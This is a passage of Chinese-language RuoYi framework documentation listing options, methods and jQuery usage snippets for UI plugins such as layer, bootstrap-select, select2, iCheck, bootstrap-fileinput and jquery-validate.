maxmin | false | 最大最小化 | 该参数值对type:1和type:2有效。默认不显示最大小化按钮。需要显示配置maxmin: true即可
fixed | true | 固定 | 即鼠标滚动时，层是否固定在可视区域。如果不想，设置fixed: false即可
resize | true | 是否允许拉伸 | 默认情况下，你可以在弹层右下角拖动来拉伸尺寸。如果对指定的弹层屏蔽该功能，设置 false即可。该参数对loading、tips层无效
resizing | null | 监听窗口拉伸动作 | 当你拖拽弹层右下角对窗体进行尺寸调整时，如果你设定了该回调，则会执行。回调返回一个参数：当前层的DOM对象
scrollbar | true | 是否允许浏览器出现滚动条 | 默认允许浏览器滚动，如果设定scrollbar: false，则屏蔽
maxWidth | 360 | 最大宽度 | 请注意：只有当area: 'auto'时，maxWidth的设定才有效。
maxHeight | 无 | 最大高度 | 请注意：只有当高度自适应时，maxHeight的设定才有效。
zIndex | 19891014 | 层叠顺序 | 一般用于解决和其它组件的层叠冲突。
move | '.layui-layer-title' | 触发拖动的元素 | 默认是触发标题区域拖拽。如果你想单独定义，指向元素的选择器或者DOM即可。如move: '.mine-move'。你还配置设定move: false来禁止拖拽
moveOut | false | 是否允许拖拽到窗口外 | 默认只能在窗口内拖拽，如果你想让拖到窗外，那么设定moveOut: true即可
moveEnd | null | 拖动完毕后的回调方法 | 默认不会触发moveEnd，如果你需要，设定moveEnd: function(layero){}即可。其中layero为当前层的DOM对象
tips | 2 | 方向和颜色 | tips层的私有参数。支持上右下左四个方向，通过1-4进行方向设定。如tips: 3则表示在元素的下面出现。有时你还可能会定义一些颜色，可以设定tips: [1, '#c00']
tipsMore | false | 是否允许多个tips | 允许多个意味着不会销毁之前的tips层。通过tipsMore: true开启
success | null | 层弹出后的成功回调方法 | 当你需要在层创建完毕时即执行一些语句，可以通过该回调。success会携带两个参数，分别是当前层DOM当前层索引。
yes | null | 确定按钮回调方法 | 该回调携带两个参数，分别为当前层索引、当前层DOM对象。
cancel | null | 右上角关闭按钮触发的回调 | 该回调携带两个参数，分别为：当前层索引参数（index）、当前层的DOM对象（layero），默认会自动触发关闭。如果不想关闭，return false即可
end | null | 层销毁后触发的回调 | 无论是确认还是取消，只要层被销毁了，end都会执行，不携带任何参数。
full | null | 最大化 | 最大化触发的回调
min | null | 最小化 | 最小化触发的回调
restore | null | 还原后 | 还原后触发的回调

内置方法。

名称 | 描述 | 备注
---|---|---
layer.ready(callback) | 初始化就绪 | 由于我们的layer内置了轻量级加载器，所以你根本不需要单独引入css等文件。但是加载总是需要过程的。当你在页面一打开就要执行弹层时，你最好是将弹层放入ready方法中
layer.open(options) | 原始核心方法 | 基本上是露脸率最高的方法，不管是使用哪种方式创建层，都是走layer.open()，创建任何类型的弹层都会返回一个当前层索引，上述的options即是基础参数
layer.alert(content, options, yes) | 普通信息框 | 它的弹出似乎显得有些高调，一般用于对用户造成比较强烈的关注，类似系统alert，但却比alert更灵便。它的参数是自动向左补齐的。通过第二个参数，可以设定各种你所需要的基础参数，但如果你不需要的话，直接写回调即可。
layer.confirm(content, options, yes, cancel) | 询问框 | 请求远程校验。url 类似系统confirm，但却远胜confirm，另外它不是和系统的confirm一样阻塞你需要把交互的语句放在回调体中。同样的，它的参数也是自动补齐的。
layer.msg(content, options, end) | 提示框 | 消息提示
layer.load(icon, options) | 加载层 | type:3的深度定制。load并不需要你传太多的参数，但如果你不喜欢默认的加载风格，你还有选择空间。icon支持传入0-2如果是0，无需传。另外特别注意一点：load默认是不会自动关闭的，因为你一般会在ajax回调体中关闭它。
layer.tips(content, follow, options) | tips层 | type:4的深度定制。也是我本人比较喜欢的一个层类型，因为它拥有和msg一样的低调和自觉，而且会智能定位，即灵活地判断它应该出现在哪边。默认是在元素右边弹出
layer.close(index) | 关闭特定层 | 关于它似乎没有太多介绍的必要，唯一让你疑惑的，可能就是这个index了吧。事实上它非常容易得到。
layer.closeAll(type) | 关闭所有层 | 如果你很懒，你不想去获取index你只想关闭。那么closeAll真的可以帮上你。如果你不指向层类型的话，它会销毁掉当前页所有的layer层。
layer.style(index, cssStyle) | 重新定义层的样式 | 该方法对loading层和tips层无效。参数index为层的索引，cssStyle允许你传入任意的css属性
layer.title(title, index) | 改变层的标题 | 使用方式：layer.title('标题变了', index)
layer.getChildFrame(selector, index) | 获取iframe页的DOM | 当你试图在当前页获取iframe页的DOM元素时，你可以用此方法。selector即iframe页的选择器
layer.getFrameIndex(windowName) | 获取特定iframe层的索引 | 此方法一般用于在iframe页关闭自身时用到。
layer.iframeAuto(index) | 指定iframe层自适应 | 调用该方法时，iframe层的高度会重新进行适应
layer.iframeSrc(index, url) | 重置特定iframe url | 似乎不怎么常用的样子。使用方式：layer.iframeSrc(index, 'http://ruoyi.vip')
layer.setTop(layero) | 置顶当前窗口 | 非常强大的一个方法，虽然一般很少用。但是当你的页面有很多很多layer窗口，你需要像Window窗体那样，点击某个窗口，该窗体就置顶在上面，那么setTop可以来轻松实现。它采用巧妙的逻辑，以使这种置顶的性能达到最优
layer.full() | 最大化 | 一般用于在自定义元素上触发最大化。
layer.min() | 最小化 | 一般用于在自定义元素上触发最大小。
layer.restore() | 还原后 | 一般用于在自定义元素上触发还原后。
layer.prompt(options, yes) | 输入层 | prompt的参数也是向前补齐的。options不仅可支持传入基础参数，还可以传入prompt专用的属性。当然，也可以不传。yes携带value 表单值index 索引elem 表单元素
layer.tab(options) | tab层 | tab层只单独定制了一个成员，即tab: []，
layer.photos(options) | 相册层 | 相册层，也可以称之为图片查看器。它的出场动画从layer内置的动画类型中随机展现。photos支持传入json和直接读取页面图片两种方式。

## bootstrap-select

 * 基于`bootstrap`的一款下拉框插件[bootstrap-select](https://github.com/snapappointments/bootstrap-select)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 下拉框 `form/select.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: bootstrap-select-css" />
2、<th:block th:include="include :: bootstrap-select-js" />

属性 | 类型 | 默认值 | 描述
---|---|---|---
actionsBox | bool | false | 当设置为true，增加了两个按钮，下拉菜单的顶部（全选和取消全选）
container | string | false | 当设置为一个字符string，追加选择一个特定的元素或选择器，例如 container: 'body'
countSelectedText | string | function | 设置当selectedTextFormat是显示文本的格式count或count > #。{0} 是所选择的量。{1}是用于选择的总可用。当设定为一个函数，第一个参数是所选择的选项的数目，并且第二个是选项的总数。该函数必须返回一个字符string
deselectAllText | string | 'Deselect All' | 当取消选择所有选项按钮上的文本actionsBox被启用
dropdownAlignRight | bool 'auto' | false | 对齐菜单，而不是左右。如果设置为'auto'，如果在左对齐没有余地菜单的全宽度的菜单会自动右对齐
dropupAuto | bool | true | 进行检查以查看其具有更多的空间，上方或下方。如果dropup有足够的空间完全打开正常，但上面有更大的空间，在dropup仍能正常打开。否则，就变成了dropup。如果dropupAuto设置为false，dropups必须手动调用
header | string | false | 增加了菜单的顶部的头部; 默认包含关闭按钮
hideDisabled | bool | false | 从菜单中删除禁用的选项和optgroups data-hide-disabled: true
iconBase | string | 'glyphicon' | 将基地使用不同的图标字体代替Glyphicons。如果改变iconBase，你也可能要更改tickIcon，以防新的图标字体使用了不同的命名方案
liveSearch | bool | false | 当设置为true，增加了一个搜索框的下拉selectpicker的顶部
liveSearchNormalize | bool | false | 设置liveSearchNormalize以true允许不区分重音的搜索
liveSearchPlaceholder | string | null | 当设置为一个字符string，一个占位符属性等于该字符string将被添加到实况搜索输入
liveSearchStyle | string | 'contains' | 当设置为'contains'，搜索将显示包含搜索到的文本选项。例如，搜索，返回鸭都为PL PL E，PL嗯，和PL antain。当设置为'startsWith'，寻找PL只会返回PL UM和PL antain
maxOptions | integer | false | 当设置为一个integer ，并在多选择，所选选项的数量不能超过给定值。该选项还可以存在作为数据属性为optgroup，在这种情况下，它仅适用于optgroup
maxOptionsText | string | function | 启用maxOptions时所显示的文本，并为给定的方案选项的最大数量已被选定。如果使用的功能，它必须返回一个数组。阵列[0]是当maxOptions被施加到整个选择元件使用的文本。阵列[1]是当maxOptions上的OPTGROUP用于使用的文本。如果使用字符string，相同的文字用于元素和OPTGROUP两者
mobile | bool | false | 当设置为true，使能选择菜单中的设备的本机菜单
multipleSeparator | string | ', ' | 坐落在分隔所选选项的按钮显示的字符
noneSelectedText | string | 'Nothing selected' | 当多个选择时所显示的文本没有选择的选择
selectAllText | string | 'Select All' | 当选择了所有选项，按钮上的文本actionsBox被启用
selectedTextFormat | 'values' 'static' 'count' | 'values' | 指定选择如何显示有多个选择。'values'显示所选择的选项（由分隔的列表multipleSeparator。'static'简单地显示所述选择元件的标题。'count'显示所选选项的总数量。'count > x'行为类似于'values'直到所选选项的数目大于x;在此之后，它的行为象'count'
selectOnTab | bool | false | 当设置为true，对待像selectpicker下拉列表中输入或空格字符制表符
showContent | bool | true | 当设置为true，显示与该按钮选择的选项（一个或多个）相关联的自定义的HTML。当设置为false，期权价值将被显示
showIcon | bool | true | 当设置为true，与在按钮选择的选项（一个或多个）相关联的显示的图标（一个或多个）
showSubtext | bool | false | 当设置为true与所述按钮选择的选项相关联，显示潜台词
showTick | bool | false | show（没有的项目上选择的选项勾选multiple属性）
size | 'auto' integer false | 'auto' | 当设置为'auto'，菜单始终打开，以显示尽可能多的项目窗口将允许在没有被切断。当设置为integer 时，菜单将显示项目的给定数量，即使下拉被切断。当设置为false，菜单会一直显示所有项目
style | string null | null | 当设置为一个字符string，添加值到该按钮的风格
tickIcon | string null | 'glyphicon-ok' | 设置要使用的图标旁边显示的“滴答”来选择的选项
title | string | null | null
width | 'auto' 'fit' css-width false | false | 当设置为auto，所述selectpicker的宽度被自动调节，以适应最宽的选项。当设置为一个css-宽度，所述selectpicker的宽度内联强制为给定值。当设置为false，所有宽度信息被删除
windowPadding | integer array | 0 | 这是在该窗口中有一个下拉菜单中不应该涉及的领域情况下非常有用-例如一个固定的头。当设置为一个integer ，同样填充将被添加到四面八方。可替代地，一个integer 数组可以在格式来使用[top, right, bottom, left]

 // selectpicker 常用方法
 $('#id').selectpicker('val'); // 取值
 $('#id').selectpicker('val', 'RuoYi'); // 单个赋值
 $('#id').selectpicker('val', ['Admin','RuoYi']); // 多选赋值
 $('#id').selectpicker('selectAll'); // 全选
 $('#id').selectpicker('deselectAll'); // 反选
 $('#id').selectpicker('render'); // 渲染
 $('#id').selectpicker('refresh'); // 刷新
 $('#id').prop('disabled', true); // 禁用
 $('#id').prop('disabled', false); // 启用
 $('#id').selectpicker('toggle'); // 切换
 $('#id').selectpicker('hide'); // 隐藏
 $('#id').selectpicker('show'); // 显示
 $('#id').selectpicker('destroy'); // 销毁
 $('#id').selectpicker('mobile'); // 适应手机模式

 $('#id').on('changed.bs.select', function (e, clickedIndex, isSelected, previousValue) {
 // 处理自己的业务
 });

## select2

 * 基于`jquery`的一款下拉框插件[select2](https://github.com/select2/select2)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 下拉框 `form/select.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: select2-css" />
2、<th:block th:include="include :: select2-js" />

属性 | 类型 | 默认值 | 描述
---|---|---|---
data | Array | Null | 数据集合，基础数据格式{id:"", text:"", selected: true, disabled: true}
width | string | 空 | 宽度
style | string | 空 | 样式
ajax | object | null | Ajax请求数据
minimumResultsForSearch | Integer | null | 设置支持搜索的最小集合，设置为负数，隐藏搜索框
minimumInputLength | Integer | 空 | 输入指定长度字符后开始搜索
multiple | boolean | false | 是否多选，默认单选
maximumSelectionLength | Integer | 空 | 支持最大的选择数量，int/function
maximumInputLength | Integer | 空 | 支持搜索的最大字符数
placeholder | String | 空 | 选择提示
allowClear | Boolean | false | 是否显示清除按钮，只有设置了placeholder才有效
closeOnSelect | Boolean | true | 是否选中后关闭选择框，默认true
templateSelection | callback | 空 | 选中项样式
templateResult | callback | 空 | 选项样式
matcher | callback | 空 | 过滤选项集合
sorter | callback | 空 | 选项结果集排序
theme | String | 空 | 主题，可以设置bootstrap主题
tags | Boolean | 空 | 是否可动态创建选项
tokenSeparators | Array | 空 | 输入时使用分隔符创建新选项
createTag | callback | 空 | 创建新标签
insertTag | callback | 空 | 在选项集合后插入标签
disabled | boolean | false | 是否失效
debug | boolean | false | 是否开启debug

 // select2 常用方法
 $('#id').select2('val'); // 取值
 $("#id").select2("val", ["RuoYi"]); // 单个赋值
 $("#id").val(["RuoYi"]).trigger("change"); // 单个赋值
 $('#id').val(['Admin', 'RuoYi']).trigger("change"); // 多个赋值
 $("#id").select2("open"); // 打开下拉框
 $("#id").select2("close"); // 关闭下拉框
 $('#id').prop('disabled', true); // 禁用
 $('#id').prop('disabled', false); // 启用
 $('#id').select2('destroy'); // 销毁

 $('#id').on('select2:select', function (e) {
 // 处理自己的业务
 });

## icheck

 * 基于`jquery`的一款表单复选框、单选框美化插件[icheck](https://github.com/dargullin/icheck)，要重新定义触发事件

事件名称 | 使用时机
---|---
ifClicked | 用户点击了自定义的输入框或与其相关联的
ifChanged | 输入框的 checked 或 disabled 状态改变了
ifChecked | 输入框的状态变为 checked
ifUnchecked | checked 状态被移除
ifDisabled | 输入框状态变为 disabled
ifEnabled | disabled 状态被移除
ifCreated | 输入框被应用了 iCheck 样式
ifDestroyed | iCheck 样式被移除

常用方法

 $('input').iCheck('check'); // 将选框选中
 $('input').iCheck('uncheck'); // 将选框取消选中
 $('input').iCheck('toggle'); // 将选框的状态反向切换
 $('input').iCheck('disable'); // 将选框禁用
 $('input').iCheck('enable'); // 将选框取消禁用
 $('input').iCheck('update'); // apply input changes, which were done outside the plugin
 $('input').iCheck('destroy'); // 移除iCheck样式

使用案例

 // ifChanged 触发时机：选框状态改变时触发
 $('input').on('ifChanged', function(obj){
 console.log($(this).val()); // 获取该复选框的value值
 console.log(obj.currentTarget.checked) // 获取该复选框当前状态是否选中
 console.log('您更改了复选框的状态');
 })

 // ifChecked 触发时机：选框选中时触发
 $('input').on('ifChecked', function(obj){
 console.log($(this).val()); // 获取该复选框的value值
 console.log('您选中了复选框');
 })

 // ifUnchecked触发时机：选框取消选中时触发
 $('input').on('ifUnchecked', function(obj){
 console.log($(this).val()); // 获取该复选框的value值
 console.log('您取消选中了复选框');
 })

 // 提交时获取选中选框的值
 var roleIds = $.form.selectCheckeds("role");
 var postIds = $.form.selectSelects("post");

## jasny-bootstrap

 * 基于`bootstrap`的功能扩展插件（含文件上传）[jasny](https://github.com/jasny/bootstrap)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 功能扩展 `form/jasny.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: jasny-bootstrap-css" />
2、<th:block th:include="include :: jasny-bootstrap-js" />

属性 | 类型 | 默认值 | 描述
---|---|---|---
name | string | 当前元素 | 使用指定元素设置

 $('#id').fileinput(options) // 初始
 $('#id').fileinput('clear') // 清除
 $('#id').fileinput('reset') // 重置

 $('#id').on('change.bs.fileinput ', function (e) {
 // 处理自己的业务
 });

## bootstrap-fileinput

 * 基于`bootstrap`的文件上传插件[bootstrap-fileinput](https://github.com/kartik-v/bootstrap-fileinput)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 文件上传 `form/upload.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: bootstrap-fileinput-css" />
2、<th:block th:include="include :: bootstrap-fileinput-js" />

属性 | 类型 | 默认值 | 描述
---|---|---|---
language | String | 'en' | 多语言设置，使用时需提前引入locales文件夹下对应的语言文件，中文zh，引入语言文件必须放在fileinput.js之后
showCaption | Boolean | true | 是否显示被选文件的简介
showBrowse | Boolean | true | 是否显示浏览按钮
showPreview | Boolean | true | 是否显示预览区域
showRemove | Boolean | true | 是否显示移除按钮
showUpload | Boolean | true | 是否显示上传按钮
showCancel | Boolean | true | 是否显示取消按钮
showClose | Boolean | true | 是否显示关闭按钮
showUploadedThumbs | Boolean | true | 这个属性是基于这样一个使用方法的：选择若干个文件后点击右下角上传按钮批量上传，待全部完成后再选择一批文件，此时之前上传成功的文件是否要保存。就是这个属性控制的。注意，点击文件缩略图下面的上传按钮不会导致之前的成功上传的文件消失，即使这里设置了true
browseOnZoneClick | Boolean | false |
autoReplace | Boolean | false | 是否自动替换当前图片，设置为true时，再次选择文件， 会将当前的文件替换掉。
generateFileId | Object | null |
previewClass | String | 空 | 添加预览按钮的类属性
captionClass | String | 空 | 添加标题类属性
frameClass | String | 'krajee-default' | 针对每个缩略图的框架
mainClass | String | 'file-caption-main' | 针对元素类属性
mainTemplate | Object | null |
purifyHtml | Boolean | true |
fileSizeGetter | Object | null |
initialCaption | String | 空 |
initialPreview | Array/Object | [] | 通过这个参数，我们可以为文件区设置一些默认的缩略图
initialPreviewDelimiter | String | '$$' |
initialPreviewAsData | Boolean | false |
initialPreviewFileType | String | 'image' |
initialPreviewConfig | Array/Object | [] |
initialPreviewThumbTags | Array/Object | [] |
previewThumbTags | Object | {} |
initialPreviewShowDelete | Boolean | true |
removeFromPreviewOnError | Boolean | false |
deleteUrl | String | 空 | 删除图片时的请求路径
deleteExtraData | Object | {} | 删除图片时额外传入的参数
overwriteInitial | Boolean | true |
previewZoomButtonIcons | Object | {prev: '',next: '',toggleheader: '',fullscreen: '',borderless: '',close: ''}, |
previewZoomButtonClasses | Object | {prev: 'btn btn-navigate',next: 'btn btn-navigate',toggleheader: 'btn btn-default btn-header-toggle',fullscreen: 'btn btn-default',borderless: 'btn btn-default',close: 'btn btn-default'}, |
preferIconicPreview | Boolean | false |
preferIconicZoomPreview | Boolean | false |
allowedPreviewTypes | undefined | undefined |
allowedPreviewMimeTypes | Object | null |
allowedFileTypes | Object | null | 接收的文件后缀，如['image', 'html', 'text', 'video', 'audio', 'flash', 'object'],不填将不限制上传文件后缀类型
allowedFileExtensions | Object | null | 指出带有哪些后缀名的文件才是被接受上传的，设置msgInvalidFileExtension可以个性化出现此错误时的错误信息
defaultPreviewContent | Object | null |
customLayoutTags | Object | {} |
customPreviewTags | Object | {} |
layoutTemplates | Object | {actionUpload: '',actionZoom: '',actionDownload: '',actionDelete: ''} | 渲染布局的每个部分的模板配置
previewFileIcon | String | 空 | 当文件无法被预览时出现在缩略图中的图标，默认是 __
previewFileIconClass | String | 'file-other-icon' |
previewFileIconSettings | Object | {} | 可以将不同的后缀的文件有不同的缩略图图标
previewFileExtSettings | Object | {} |
buttonLabelClass | String | 'hidden-xs' |
browseIcon | String | 空 |
browseClass | String | 'btn btn-primary' | 指出了右下角选择按钮的样式。一般尽量不要用btn-sm和btn-lg，会和左边的输入框不协调
removeIcon | String | 空 | 删除按钮相关的属性
removeClass | String | 'btn btn-default' |
cancelIcon | String | 空 |
cancelClass | String | 'btn btn-default' |
uploadIcon | String | 空 | 上传按钮相关的属性
uploadClass | String | 'btn btn-default' |
uploadUrl | String | null | 上传文件路径
uploadAsync | boolean | true | 是否为异步上传
uploadExtraData | Object | {} | 上传文件时额外传递的参数设置
zoomModalHeight | number | 480 |
minImageWidth | String | null | 图片的最小宽度
minImageHeight | String | null | 图片的最小高度
maxImageWidth | String | null | 图片的最大宽度
maxImageHeight | String | null | 图片的最大高度
resizeImage | Boolean | false |
resizePreference | String | 'width' |
resizeQuality | number | 0.92 |
resizeDefaultImageType | String | 'image/jpeg' |
minFileSize | number | 0 | 单位为kb，上传文件的最小大小值
maxFileSize | number | 0 | 单位为kb，如果为0表示不限制文件大小
resizeDefaultImageType | number | 25600(25MB) |
minFileCount | number | 0 | 表示同时最小上传的文件个数
maxFileCount | number | 0 | 表示允许同时上传的最大文件个数
validateInitialCount | Boolean | false |
msgValidationErrorClass | String | 'text-danger' |
msgValidationErrorIcon | String | 空 |
msgErrorClass | String | 'file-error-message' |
progressThumbClass | String | "progress-bar progress-bar-success progress-bar-striped active" |
rogressClass | String | "progress-bar progress-bar-success progress-bar-striped active" |
progressCompleteClass | String | "progress-bar progress-bar-success" |
progressErrorClass | String | "progress-bar progress-bar-danger" |
progressUploadThreshold | number | 99 |
previewFileType | String | 'image' | 预览文件类型,内置['image', 'html', 'text', 'video', 'audio', 'flash', 'object',‘other‘]等格式
elCaptionContainer | String | null |
elCaptionText | String | null | 设置标题栏提示信息
elPreviewContainer | String | null |
elPreviewImage | String | null |
elPreviewStatus | String | null |
elErrorContainer | String | null |
errorCloseButton | String | ×' |
slugCallback | function | null | 选择后未上传前 回调方法
dropZoneEnabled | Boolean | true | 是否显示拖拽区域
dropZoneTitleClass | String | 'file-drop-zone-title' | 拖拽区域类属性设置
fileActionSettings | Object | {} | 设置预览图片的显示样式
otherActionButtons | String | 空 | 编码设置
textEncoding | String | 'UTF-8' |
ajaxSettings | Object | {} |
ajaxDeleteSettings | Object | {} |
showAjaxErrorDetails | Boolean | true |

Method说明。

方法名 | 描述
---|---
fileerror | 异步上传错误结果处理$('#uploadfile').on('fileerror', function(event, data, msg) {});
fileuploaded | 异步上传成功结果处理$("#uploadfile").on("fileuploaded", function (event, data, previewId, index) {})
filebatchuploaderror | 批量上传错误结果处理$('#uploadfile').on('filebatchuploaderror', function(event, data, msg) {});
filebatchuploadsuccess | 批量上传成功结果处理$('#uploadfile').on('filepreupload', function(event, data, previewId, index) {});
filebatchselected | 选择文件后处理事件$("#fileinput").on("filebatchselected", function(event, files) {});
upload | 文件上传方法$("#fileinput").fileinput("upload");
fileuploaded | 上传成功后处理方法$("#fileinput").on("fileuploaded", function(event, data, previewId, index) {});
filereset | Possible values: http, https, ws, wss.
fileclear | 点击浏览框右上角X 清空文件前响应事件$("#fileinput").on("fileclear",function(event, data, msg){});
filecleared | 点击浏览框右上角X 清空文件后响应事件$("#fileinput").on("filecleared",function(event, data, msg){});
fileimageuploaded | 在预览框中图片已经完全加载完毕后回调的事件

## bootstrap-duallistbox

 * 基于`bootstrap`的双重列表框插件[bootstrap-duallistbox](https://github.com/istvan-ujjmeszaros/bootstrap-duallistbox)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 左右互选组件 `form/duallistbox.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: bootstrap-duallistbox-css" />
2、<th:block th:include="include :: bootstrap-duallistbox-js" />

属性 | 默认值 | 描述
---|---|---
bootstrap2Compatible | false | 兼容bootstrap2
filterTextClear | 'show all' | 清空过滤条件按钮的文本
filterPlaceHolder | 'Filter' | 过滤条件的input框的placeholder
moveSelectedLabel | 'Move selected' | 添加选中option按钮的label
moveAllLabel | 'Move all' | 添加全部option按钮的label
removeSelectedLabel | 'Remove selected' | 移除选中option按钮的label
removeAllLabel | 'Remove all' | 移除全部option按钮的label
moveOnSelect | true | 是否移动选中的option:为false时,moveSelected和removeSelected的按钮显示生效:默认为true;为true只能光标连续选取,松开鼠标,选中的项会移动;为false则可配合键盘的Ctrl和Shift使用,点击moveSelectedLabel和removeSelectedLabel的按钮, option才会移动
preserveSelectionOnMove | false | 'moved'或'all'时，展示移动到target列表中的元素（背景色显示）。配合moveOnSelect为false使用
selectedListLabel | false | 已选中list的label
nonSelectedListLabel | false | 未选中list的label
helperSelectNamePostfix | '_helper' | 为selector的name的后缀为_helper,朱选中的list后面拼接1,已选中的拼接2:也可通过 setHelperSelectNamePostfix(value, refresh)方法修改
selectorMinimalHeight | 100 | selector的最小高度,小于元素的height()则高度的值为height()
showFilterInputs | true | 是否显示过滤的nput输入框,默认tue显示;为fase则过滤相关的内容不起作用、不显示
nonSelectedFilter | '' | 未选中option的过滤条件,默认为空字符串,也可用正则方式,例如:ion([7-9][1]0-2)过滤7、8、9、10、11、12
selectedFilter | '' | 已选中option的过滤条件,默认为空字符串;参考:nonSelectedFilter;-般不设置已选中的过滤条件,会导致某些选中的项不在已选中option的过滤条件范围内,无法显示
infoText | 'Showing all {0}' | 未输入过滤条件时,选中/未选中option共几项
infoTextFiltered | 'Filtered {0} from {1}' | 过滤信息,默认< span class="label label-Warning">Filtered{0} from {1}。从m项中筛选n项
infoTextEmpty | 'Empty list' | 当筛选条件为'',且选中/未选中列表无option时显示的内容
filterOnValues | false | 过滤选项的值
eventMoveoverride | false | 设置为true,可自定义moveSelected的事件
eventMoveAlloverride | false | 设置为true,可自定义moveAll的事件
eventRemoveOverride | false | 设置为true,可自定义removeSelectecd的事件
eventRemoveAlloverride | false | 设置为true,可自定义removeAll的事件

Method说明。

方法名 | 描述
---|---
refresh() | 更新UI插件元素
destroy() | 恢复原始元素
getContainer() | 获取容器元素
setBootstrap2Compatible(value, refresh) | 更改 bootstrap2Compatible 参数
setFilterTextClear(value, refresh) | 更改 filterTextClear 参数
setFilterPlaceHolder(value, refresh) | 更改 filterPlaceHolder 参数
setMoveSelectedLabel(value, refresh) | 更改 moveSelectedLabel 参数
setMoveAllLabel(value, refresh) | 更改 moveAllLabel 参数
setRemoveSelectedLabel(value, refresh) | 更改 removeSelectedLabel 参数
setRemoveAllLabel(value, refresh) | 更改 removeAllLabel 参数
setMoveOnSelect(value, refresh) | 更改 moveOnSelect 参数
setPreserveSelectionOnMove(value, refresh) | 更改 preserveSelectionOnMove 参数
setSelectedListLabel(value, refresh) | 更改 selectedListLabel 参数
setNonSelectedListLabel(value, refresh) | 更改 nonSelectedListLabel 参数
setHelperSelectNamePostfix(value, refresh) | 更改 helperSelectNamePostfix 参数
setSelectOrMinimalHeight(value, refresh) | 更改 selectorMinimalHeight 参数
setShowFilterInputs(value, refresh) | 更改 showFilterInputs 参数
setNonSelectedFilter(value, refresh) | 更改 nonSelectedFilter 参数
setSelectedFilter(value, refresh) | 更改 selectedFilter 参数
setInfoText(value, refresh) | 更改 infoText 参数
setInfoTextFiltered(value, refresh) | 更改 infoTextFiltered 参数
setInfoTextEmpty(value, refresh) | 更改 infoTextEmpty 参数
setFilterOnValues(value, refresh) | 更改 filterOnValues 参数

## jquery-validate

 * 基于`jquery`的一款表单验证插件[jquery-validate](https://github.com/jquery-validation/jquery-validation)

`jquery-validate`插件为表单提供了强大的验证功能，让客户端表单验证变得更简单，同时提供了大量的定制选项，满足应用程序各种需求。 该插件捆绑了一套有用的验证方法，包括 URL 和电子邮件验证，同时提供了一个用来编写用户自定义方法的 API。

代码演示参考 若依系统 → 实例演示 → 表单元素 → 表单验证 `form/validate.html`

默认校验规则。

属性 | 描述
---|---
required:true | 必须输入的字段
remote:"/action" | 使用ajax方法调用action验证输入值
email:true | 必须输入正确格式的电子邮件
url:true | 必须输入正确格式的网址
date:true | 必须输入正确格式的日期。日期校验 ie6 出错，慎用
dateISO:true | 必须输入正确格式的日期（ISO），例如：2009-06-23，1998/01/22。只验证格式，不验证有效性
number:true | 必须输入合法的数字（负数，小数）
digits:true | 必须输入整数
creditcard: | 必须输入合法的信用卡号
equalTo:"#field" | 输入值必须和 #field 相同
accept: | 输入拥有合法后缀名的字符串（上传文件的后缀）
maxlength:5 | 输入长度最多是 5 的字符串（汉字算一个字符）
minlength:10 | 输入长度最小是 10 的字符串（汉字算一个字符）
rangelength:[5,10] | 输入长度必须介于 5 和 10 之间的字符串（汉字算一个字符）
range:[5,10] | 输入值必须介于 5 和 10 之间
max:5 | 输入值不能大于 5
min:10 | 输入值不能小于 10
isIp:true | IP地址验证
isPhone:true | 手机号码验证
isTel:true | 电话号码验证
isName:true | 姓名验证
isUserName:true | 用户名验证
isIdentity:true | 身份证验证
isBirth:true | 出生日期验证

内置验证方式。

名称 | 类型 | 描述
---|---|---
required() | Boolean | 必填验证元素
required(dependency-expression) | Boolean | 必填元素依赖于表达式的结果
required(dependency-callback) | Boolean | 必填元素依赖于回调函数的结果
remote(url) | Boolean | 请求远程校验。url 通常是一个远程调用方法
minlength(length) | Boolean | 设置最小长度
maxlength(length) | Boolean | 设置最大长度
rangelength(range) | Boolean | 设置一个长度范围 [min,max]
min(value) | Boolean | 设置最小值
max(value) | Boolean | 设置最大值
email() | Boolean | 验证电子邮箱格式
range(range) | Boolean | 设置值的范围
url() | Boolean | 验证 URL 格式
date() | Boolean | 验证日期格式（类似 30/30/2008 的格式，不验证日期准确性只验证格式）
dateISO() | Boolean | 验证 ISO 类型的日期格式
dateDE() | Boolean | 验证德式的日期格式（29.04.1994 或 1.1.2006）
number() | Boolean | 验证十进制数字（包括小数的）
digits() | Boolean | 验证整数
creditcard() | Boolean | 验证信用卡号
accept(extension) | Boolean | 验证相同后缀名的字符串
equalTo(other) | Boolean | 验证两个输入框的内容是否相同
phoneUS() | Boolean | 验证美式的电话号码

验证的触发方式修改。

触发方式 | 类型 | 默认值 | 描述
---|---|---|---
onsubmit | Boolean | true | 提交时验证。设置为 false 就用其他方法去验证
onfocusout | Boolean | true | 失去焦点时验证（不包括复选框/单选按钮）
onkeyup | Boolean | true | 在 keyup 时验证
onclick | Boolean | true | 在点击复选框和单选按钮时验证
focusInvalid | Boolean | true | 提交表单后，未通过验证的表单（第一个或提交之前获得焦点的未通过验证的表单）会获得焦点
focusCleanup | Boolean | false | 如果是 true 那么当未通过验证的元素获得焦点时，移除错误提示。避免和 focusInvalid 一起用

## bootstrap-suggest

 * 基于`bootstrap`的按钮式下拉菜单组件的搜索建议插件[bootstrap-suggest](https://github.com/lzwme/bootstrap-suggest-plugin)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 搜索自动补全 `form/autocomplete.html`（项目使用需要引入js）

<th:block th:include="include :: bootstrap-suggest-js" />

属性 | 默认值 | 描述
---|---|---
url | null | 请求数据的 URL 地址
jsonp | null | 设置此参数名，将开启jsonp功能，否则使用json数据结构
data | [] | 提示所用的数据，注意格式
indexId | 0 | 每组数据的第几个数据，作为input输入框的 data-id，设为 -1 且 idField 为空则不设置此值
indexKey | 0 | 每组数据的第几个数据，作为input输入框的内容
idField | '' | 每组数据的哪个字段作为 data-id，优先级高于 indexId 设置（推荐）
keyField | '' | 每组数据的哪个字段作为输入框内容，优先级高于 indexKey 设置（推荐）
autoSelect | true | 键盘向上/下方向键时，是否自动选择值
allowNoKeyword | TRUE | 是否允许无关键字时请求数据
